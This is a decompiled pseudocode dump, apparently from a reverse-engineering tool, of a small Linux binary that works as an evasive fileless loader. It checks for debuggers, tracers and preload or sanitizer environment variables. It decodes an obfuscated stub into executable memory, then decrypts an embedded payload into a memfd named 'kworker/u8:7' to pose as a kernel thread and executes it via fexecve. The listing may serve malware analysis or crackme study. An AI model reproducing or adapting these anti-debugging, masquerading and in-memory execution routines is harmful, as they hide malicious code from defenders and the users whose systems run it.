// --- Function: .init_proc ---
__int64 (**init_proc())(void)
{
  __int64 (**result)(void); // rax

  result = &_gmon_start__;
  if ( &_gmon_start__ )
    return (__int64 (**)(void))_gmon_start__();
  return result;
}


// --- Function: sub_1020 ---
void sub_1020()
{
  JUMPOUT(0LL);
}


// --- Function: .getenv ---
// attributes: thunk
char *getenv(const char *name)
{
  return getenv(name);
}


// --- Function: .free ---
// attributes: thunk
void free(void *ptr)
{
  free(ptr);
}


// --- Function: .unlink ---
// attributes: thunk
int unlink(const char *name)
{
  return unlink(name);
}


// --- Function: .strncmp ---
// attributes: thunk
int strncmp(const char *s1, const char *s2, size_t n)
{
  return strncmp(s1, s2, n);
}


// --- Function: ._exit ---
// attributes: thunk
void __noreturn _exit(int status)
{
  exit(status);
}


// --- Function: .puts ---
// attributes: thunk
int puts(const char *s)
{
  return puts(s);
}


// --- Function: .write ---
// attributes: thunk
ssize_t write(int fd, const void *buf, size_t n)
{
  return write(fd, buf, n);
}


// --- Function: .fclose ---
// attributes: thunk
int fclose(FILE *stream)
{
  return fclose(stream);
}


// --- Function: .mmap ---
// attributes: thunk
void *mmap(void *addr, size_t len, int prot, int flags, int fd, __off_t offset)
{
  return mmap(addr, len, prot, flags, fd, offset);
}


// --- Function: .snprintf ---
// attributes: thunk
int snprintf(char *s, size_t maxlen, const char *format, ...)
{
  return snprintf(s, maxlen, format);
}


// --- Function: .lseek ---
// attributes: thunk
__off_t lseek(int fd, __off_t offset, int whence)
{
  return lseek(fd, offset, whence);
}


// --- Function: .fgets ---
// attributes: thunk
char *fgets(char *s, int n, FILE *stream)
{
  return fgets(s, n, stream);
}


// --- Function: .execve ---
// attributes: thunk
int execve(const char *path, char *const argv[], char *const envp[])
{
  return execve(path, argv, envp);
}


// --- Function: .calloc ---
// attributes: thunk
void *calloc(size_t nmemb, size_t size)
{
  return calloc(nmemb, size);
}


// --- Function: .fexecve ---
// attributes: thunk
int fexecve(int fd, char *const argv[], char *const envp[])
{
  return fexecve(fd, argv, envp);
}


// --- Function: .syscall ---
// attributes: thunk
__int64 syscall(__int64 sysno, ...)
{
  return syscall(sysno);
}


// --- Function: .prctl ---
// attributes: thunk
int prctl(int option, ...)
{
  return prctl(option);
}


// --- Function: .malloc ---
// attributes: thunk
void *malloc(size_t size)
{
  return malloc(size);
}


// --- Function: .mkstemp ---
// attributes: thunk
int mkstemp(char *a1)
{
  return mkstemp(a1);
}


// --- Function: .munmap ---
// attributes: thunk
int munmap(void *addr, size_t len)
{
  return munmap(addr, len);
}


// --- Function: .fchmod ---
// attributes: thunk
int fchmod(int fd, __mode_t mode)
{
  return fchmod(fd, mode);
}


// --- Function: .mprotect ---
// attributes: thunk
int mprotect(void *addr, size_t len, int prot)
{
  return mprotect(addr, len, prot);
}


// --- Function: .fopen ---
// attributes: thunk
FILE *fopen(const char *filename, const char *modes)
{
  return fopen(filename, modes);
}


// --- Function: .strstr ---
// attributes: thunk
char *strstr(const char *haystack, const char *needle)
{
  return strstr(haystack, needle);
}


// --- Function: __cxa_finalize ---
// attributes: thunk
int __fastcall _cxa_finalize(void *a1)
{
  return __cxa_finalize(a1);
}


// --- Function: main ---
__int64 __fastcall main(__int64 a1, char **a2, char **a3)
{
  unsigned int v3; // ebp
  __int64 v6; // rcx
  unsigned __int64 v7; // rdx
  __int64 v8; // r9
  unsigned __int64 v9; // rax
  __int16 *v10; // r12
  _WORD *v11; // r13
  __int16 v12; // r14
  char v13; // r15
  _BYTE *v14; // rdi
  unsigned __int64 v15; // rax
  char v16; // si
  __int16 v17; // dx
  unsigned __int64 v18; // rax
  char *v19; // rcx
  unsigned __int64 v20; // rax
  __int64 v21; // rdx
  unsigned __int64 v22; // rax
  void (__fastcall *v23)(unsigned int *, void (__fastcall __noreturn *)(), unsigned __int64); // rbx
  __int64 i; // rcx
  unsigned __int64 v25; // rdx
  __int64 v26; // rcx
  __int64 j; // rdx
  __int64 v28; // rax
  __int64 v29; // rax
  unsigned __int64 v30; // [rsp+8h] [rbp-70h]
  __int16 v31; // [rsp+10h] [rbp-68h]
  __int64 v32; // [rsp+18h] [rbp-60h]
  unsigned int v33; // [rsp+20h] [rbp-58h] BYREF
  char **v34; // [rsp+28h] [rbp-50h]
  unsigned __int64 v35; // [rsp+30h] [rbp-48h]

  v3 = a1;
  if ( !(unsigned int)sub_1660(a1, a2, a3) )
  {
    v6 = 0LL;
    v32 = 0x6D6F64656C5F6261LL;
    do
    {
      v7 = byte_2100[v6];
      v8 = v6++;
      v9 = 0xC4CEB9FE1A85EC53LL
         * (((0xFF51AFD7ED558CCDLL * (v32 ^ (v8 << 8) ^ v7 ^ ((v32 ^ (v8 << 8) ^ v7) >> 33))) >> 29) ^ (0xFF51AFD7ED558CCDLL * (v32 ^ (v8 << 8) ^ v7 ^ ((v32 ^ (v8 << 8) ^ v7) >> 33))));
      v32 = HIDWORD(v9) ^ v9;
    }
    while ( v6 != 32 );
    if ( (WORD2(v9) ^ (unsigned __int16)v9) == 4919 )
      write(2, "", 0LL);
    v10 = (__int16 *)&unk_21C0;
    v11 = &unk_2120;
    v31 = 21599;
    while ( 1 )
    {
      v12 = *v10;
      v30 = ((unsigned __int8)*v11 ^ (unsigned __int8)(13 * *v10)) & 0x7F;
      v13 = (*v11 ^ (13 * *v10)) & 0x7F;
      v14 = malloc(v30 + 16);
      if ( v14 )
      {
        v15 = 0LL;
        v16 = v12 ^ v13;
        while ( v15 < v30 )
        {
          v14[v15] = v15 ^ v16;
          v17 = (unsigned __int8)(v15++ ^ v16);
          v31 = 9 * v31 + v17;
        }
        free(v14);
      }
      ++v10;
      ++v11;
      if ( v10 == (__int16 *)&unk_224C )
      {
        if ( (v31 & 0xFFF) == 677LL )
          write(2, "", 0LL);
        v33 = v3;
        v34 = a2;
        v18 = v3 ^ 0x4347495F53433030LL;
        if ( a2 )
        {
          v19 = *a2;
          if ( *a2 )
          {
            while ( 1 )
            {
              v21 = (unsigned __int8)*v19;
              if ( !(_BYTE)v21 )
                break;
              ++v19;
              v20 = 0xFF51AFD7ED558CCDLL * (v18 ^ v21 ^ ((v18 ^ v21) >> 33));
              v18 = ((0xC4CEB9FE1A85EC53LL * ((v20 >> 29) ^ v20)) >> 32) ^ (0xC4CEB9FE1A85EC53LL * ((v20 >> 29) ^ v20));
            }
          }
        }
        v22 = 0xFF51AFD7ED558CCDLL * (((v18 ^ 0x51A17E076D7B87A6LL) >> 33) ^ v18 ^ 0x51A17E076D7B87A6LL);
        v35 = ((0xC4CEB9FE1A85EC53LL * ((v22 >> 29) ^ v22)) >> 32) ^ (0xC4CEB9FE1A85EC53LL * ((v22 >> 29) ^ v22));
        v23 = (void (__fastcall *)(unsigned int *, void (__fastcall __noreturn *)(), unsigned __int64))mmap(0LL, 0x16uLL, 3, 34, -1, 0LL);
        if ( v23 != (void (__fastcall *)(unsigned int *, void (__fastcall __noreturn *)(), unsigned __int64))-1LL )
        {
          for ( i = 0LL; i != 22; ++i )
          {
            v25 = ((0x94D049BB133111EBLL
                  * (((0xBF58476D1CE4E5B9LL
                     * (((0xCBADF36E7A997CD5LL - 0x6B2FB644ECCEEE15LL * i) >> 30) ^ (0xCBADF36E7A997CD5LL
                                                                                   - 0x6B2FB644ECCEEE15LL * i))) >> 27) ^ (0xBF58476D1CE4E5B9LL * (((0xCBADF36E7A997CD5LL - 0x6B2FB644ECCEEE15LL * i) >> 30) ^ (0xCBADF36E7A997CD5LL - 0x6B2FB644ECCEEE15LL * i))))) >> 31) ^ (0x94D049BB133111EBLL * (((0xBF58476D1CE4E5B9LL * (((0xCBADF36E7A997CD5LL - 0x6B2FB644ECCEEE15LL * i) >> 30) ^ (0xCBADF36E7A997CD5LL - 0x6B2FB644ECCEEE15LL * i))) >> 27) ^ (0xBF58476D1CE4E5B9LL * (((0xCBADF36E7A997CD5LL - 0x6B2FB644ECCEEE15LL * i) >> 30) ^ (0xCBADF36E7A997CD5LL - 0x6B2FB644ECCEEE15LL * i)))));
            *((_BYTE *)v23 + i) = (v25 >> 23) ^ (v25 >> 7) ^ v25 ^ byte_2250[i] ^ (49 * i - 101) ^ (v25 >> 41);
          }
          v26 = 0xCBF29CE484222325LL;
          for ( j = 0LL; j != 22; ++j )
          {
            v28 = *((unsigned __int8 *)v23 + j);
            v29 = v26 ^ v28;
            v26 = 0x100000001B3LL * v29;
          }
          if ( v29 == 0x1E7DAB13A3F2CCA7LL && !mprotect(v23, 0x16uLL, 5) )
          {
            v23(&v33, sub_1830, v35);
            _exit(119);
          }
          munmap(v23, 0x16uLL);
        }
        _exit(118);
      }
    }
  }
  puts("ok");
  return 0LL;
}


// --- Function: start ---
// positive sp value has been detected, the output may be wrong!
void __fastcall __noreturn start(__int64 a1, __int64 a2, void (*a3)(void))
{
  __int64 v3; // rax
  int v4; // esi
  __int64 v5; // [rsp-8h] [rbp-8h] BYREF
  char *retaddr; // [rsp+0h] [rbp+0h] BYREF

  v4 = v5;
  v5 = v3;
  _libc_start_main((int (__fastcall *)(int, char **, char **))main, v4, &retaddr, 0LL, 0LL, a3, &v5);
  __halt();
}


// --- Function: sub_15A0 ---
void *sub_15A0()
{
  return &unk_8010;
}


// --- Function: sub_15D0 ---
__int64 sub_15D0()
{
  return 0LL;
}


// --- Function: sub_1610 ---
void *sub_1610()
{
  void *result; // rax

  if ( !byte_8028 )
  {
    if ( &__cxa_finalize )
      _cxa_finalize(off_8008);
    result = sub_15A0();
    byte_8028 = 1;
  }
  return result;
}


// --- Function: sub_1650 ---
// attributes: thunk
__int64 sub_1650()
{
  return sub_15D0();
}


// --- Function: sub_1660 ---
__int64 sub_1660()
{
  unsigned int v0; // ebx
  FILE *v2; // rbp
  int v3; // ebx
  FILE *v4; // r13
  __int64 v5; // rbx
  char *i; // rax
  int v7; // edx
  char v8[10]; // [rsp+0h] [rbp-2C8h] BYREF
  char v9; // [rsp+Ah] [rbp-2BEh] BYREF
  char s[552]; // [rsp+A0h] [rbp-228h] BYREF

  prctl(4, 0LL, 0LL, 0LL, 0LL);
  if ( getenv("LD_PRELOAD")
    || getenv("LD_AUDIT")
    || getenv("GCONV_PATH")
    || getenv("ASAN_OPTIONS")
    || getenv("UBSAN_OPTIONS")
    || getenv("RR_TRACE_DIR") )
  {
    return 1;
  }
  else
  {
    v2 = fopen("/proc/self/status", "r");
    if ( v2 )
    {
      do
      {
        if ( !fgets(v8, 160, v2) )
        {
          fclose(v2);
          goto LABEL_14;
        }
        v3 = strncmp(v8, "TracerPid:", 0xAuLL);
      }
      while ( v3 );
      for ( i = &v9; *i == 32 || *i == 9; ++i )
        ;
      while ( 1 )
      {
        v7 = *i;
        if ( (unsigned __int8)(*i - 48) > 9u )
          break;
        ++i;
        v3 = 10 * v3 + v7 - 48;
      }
      fclose(v2);
      if ( v3 )
        return 1;
LABEL_14:
      v4 = fopen("/proc/self/maps", "r");
      if ( !v4 )
        return 0;
LABEL_15:
      if ( fgets(s, 512, v4) )
      {
        v5 = 0LL;
        while ( !strstr(s, (&off_7CC0)[v5]) )
        {
          if ( ++v5 == 8 )
            goto LABEL_15;
        }
        v0 = 1;
      }
      else
      {
        v0 = 0;
      }
      fclose(v4);
    }
    else
    {
      return 0;
    }
  }
  return v0;
}


// --- Function: sub_1830 ---
void __fastcall __noreturn sub_1830(__int64 a1, __int64 a2)
{
  unsigned __int64 v2; // rsi
  const char **v3; // r15
  _BYTE *v4; // rbx
  __int64 v5; // rsi
  __int64 v6; // r8
  __int64 v7; // rdi
  __int64 v8; // rdx
  unsigned __int64 v9; // r15
  int v10; // er9
  unsigned __int64 v11; // r8
  char *v12; // r10
  unsigned __int64 v13; // rax
  unsigned __int64 v14; // rax
  unsigned __int64 v15; // rax
  char v16; // si
  __int64 v17; // rcx
  __int64 i; // rdx
  __int64 v19; // rax
  __int64 v20; // rax
  int v21; // er12
  unsigned __int64 v22; // rbp
  ssize_t v23; // rax
  char **v24; // rbx
  const char *v25; // rax
  __int64 j; // rax
  __int64 v27; // [rsp+0h] [rbp-98h]
  __int64 v28; // [rsp+8h] [rbp-90h]
  int v29; // [rsp+14h] [rbp-84h]
  const char **v30; // [rsp+18h] [rbp-80h]
  __m128i templatea; // [rsp+20h] [rbp-78h] BYREF

  if ( !a1
    || *(_QWORD *)(a1 + 16) != a2
    || (v2 = a2 ^ 0x93F72758F8EA3863LL,
        (((0xC4CEB9FE1A85EC53LL
         * (((0xFF51AFD7ED558CCDLL * (v2 ^ (v2 >> 33))) >> 29) ^ (0xFF51AFD7ED558CCDLL * (v2 ^ (v2 >> 33))))) >> 32) ^ (0xC4CEB9FE1A85EC53LL * (((0xFF51AFD7ED558CCDLL * (v2 ^ (v2 >> 33))) >> 29) ^ (0xFF51AFD7ED558CCDLL * (v2 ^ (v2 >> 33)))))) == 1111638594) )
  {
    _exit(117);
  }
  v3 = *(const char ***)(a1 + 8);
  v29 = *(_DWORD *)a1;
  v4 = calloc(1uLL, 0x4470uLL);
  if ( v4 )
  {
    v30 = v3;
    v5 = 0LL;
    v27 = 0LL;
    do
    {
      v6 = word_21C0[v5];
      v7 = word_2120[v5];
      v8 = 251 * v6;
      v9 = v7 + 251 * v6;
      if ( v9 > 0x4470 )
        goto LABEL_22;
      if ( word_2120[v5] )
      {
        v28 = v5;
        v10 = 37 * v6 + 93;
        v11 = 0xB671BECC5A3B9F21LL * v6;
        v12 = (char *)&unk_2280 + v27 - v8;
        do
        {
          v13 = v11;
          v11 -= 0x2917014799A6026DLL;
          v14 = v8
              - 0x604DE39AE16720DBLL
              - 0x5DB4512B69C11BF9LL * (((v13 ^ 0x348B988B76753C13LL) >> 29) ^ v13 ^ 0x348B988B76753C13LL);
          v15 = __ROL8__(v14, ((unsigned __int8)v8 & 0x1Fu) + 1) ^ v14;
          v16 = v10 ^ v12[v8];
          v10 += 11;
          v4[v8++] = ((unsigned int)((0x94D049BB133111EBLL * v15) >> 32) >> 5) ^ (-21 * v15) ^ v16 ^ ((0x94D049BB133111EBLL * v15) >> 11);
        }
        while ( v9 != v8 );
        v5 = v28;
      }
      ++v5;
      v27 += v7;
    }
    while ( v5 != 70 );
    if ( v27 == 17520 )
    {
      v17 = 0xCBF29CE484222325LL;
      for ( i = 0LL; i != 17520; ++i )
      {
        v19 = (unsigned __int8)v4[i];
        v20 = v17 ^ v19;
        v17 = 0x100000001B3LL * v20;
      }
      if ( v20 == 0x108817E2C77CB691LL )
      {
        v21 = syscall(319LL, "kworker/u8:7", 0LL, v17);
        if ( v21 < 0 )
        {
          templatea = _mm_load_si128((const __m128i *)&xmmword_66F0);
          strcpy(&templatea.m128i_i8[15], "-XXXXXX");
          v21 = mkstemp(templatea.m128i_i8);
          if ( v21 < 0 )
            _exit(113);
          unlink(templatea.m128i_i8);
        }
        v22 = 0LL;
        while ( 1 )
        {
          v23 = write(v21, &v4[v22], 17520 - v22);
          if ( v23 <= 0 )
            break;
          v22 += v23;
          if ( v22 > 0x446F )
          {
            free(v4);
            lseek(v21, 0LL, 0);
            fchmod(v21, 0x1C0u);
            v24 = (char **)calloc(v29 + 1LL, 8uLL);
            if ( v24 )
            {
              v25 = "x";
              if ( v30 )
              {
                v25 = *v30;
                if ( !*v30 )
                  v25 = "x";
              }
              *v24 = (char *)v25;
              for ( j = 0LL; v29 > (int)++j; v24[j] = (char *)v30[j] )
                ;
              fexecve(v21, v24, environ);
              snprintf(templatea.m128i_i8, 0x40uLL, "/proc/self/fd/%d", (unsigned int)v21);
              execve(templatea.m128i_i8, v24, environ);
              _exit(116);
            }
            _exit(115);
          }
        }
        _exit(114);
      }
    }
LABEL_22:
    free(v4);
  }
  _exit(112);
}


// --- Function: .term_proc ---
void term_proc()
{
  ;
}


